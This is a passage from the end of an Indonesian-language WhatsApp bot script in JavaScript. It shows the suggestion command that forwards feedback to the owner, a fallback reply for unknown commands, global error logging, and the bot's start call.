            await sock.sendMessage(from, { text: `💡 *SARAN TERKIRIM*\n\nTerima kasih atas sarannya: "${fullArgs}"` });
            
            // Kirim ke owner
            await sock.sendMessage(OWNER_NUMBER + '@s.whatsapp.net', { 
                text: `💡 *SARAN BARU*\n\nDari: @${senderNumber}\nSaran: ${fullArgs}`,
                mentions: [sender]
            });
            return;
        }

        // ==================== DEFAULT RESPONSE ====================
        if (command && !['menu', 'help'].includes(command)) {
            await sock.sendMessage(from, { text: `❌ Perintah .${command} tidak ditemukan. Ketik .menu untuk melihat 500+ fitur.` });
        }
    });
}

// ==================== ERROR HANDLER ====================
process.on('uncaughtException', (err) => {
    console.log('❌ Uncaught Exception:', err.message);
});

process.on('unhandledRejection', (err) => {
    console.log('❌ Unhandled Rejection:', err.message);
});

// ==================== START BOT ====================
start();
